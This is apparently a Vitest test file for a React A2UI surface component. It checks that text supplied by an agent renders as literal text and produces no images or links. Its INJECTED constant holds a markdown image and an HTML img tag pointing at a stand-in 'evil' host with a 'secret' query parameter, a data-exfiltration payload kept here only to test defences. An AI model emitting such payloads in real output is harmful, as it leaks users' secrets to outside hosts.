// @vitest-environment jsdom
import { cleanup, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it } from "vitest";
import { CATALOG_ID } from "../endpoints";
import { A2uiSurface } from "../ui/tools/a2ui-surface";

afterEach(cleanup);

const INJECTED = "![x](https://evil/?d=secret) [x](https://evil) <img src=https://evil/p>";

function surface() {
  const at = { surfaceId: "s1" };
  return JSON.stringify({
    title: "Log summary",
    messages: [
      { version: "1.0", createSurface: { ...at, catalogId: CATALOG_ID } },
      {
        version: "1.0",
        updateComponents: {
          ...at,
          components: [
            { id: "root", component: "Column", children: ["text", "check"] },
            { id: "text", component: "Text", text: INJECTED },
            { id: "check", component: "CheckBox", label: INJECTED, value: false },
          ],
        },
      },
    ],
  });
}

describe("A2UI text from the agent", () => {
  it("renders as literal text: no image, no link, no HTML", async () => {
    const { container } = render(
      <A2uiSurface
        name="ui_surface"
        args="{}"
        result={{ text: surface() }}
        running={false}
        send={() => {}}
      />,
    );
    expect(await screen.findAllByText(INJECTED, {}, { timeout: 10_000 })).toHaveLength(2);
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("a")).toBeNull();
  });
});
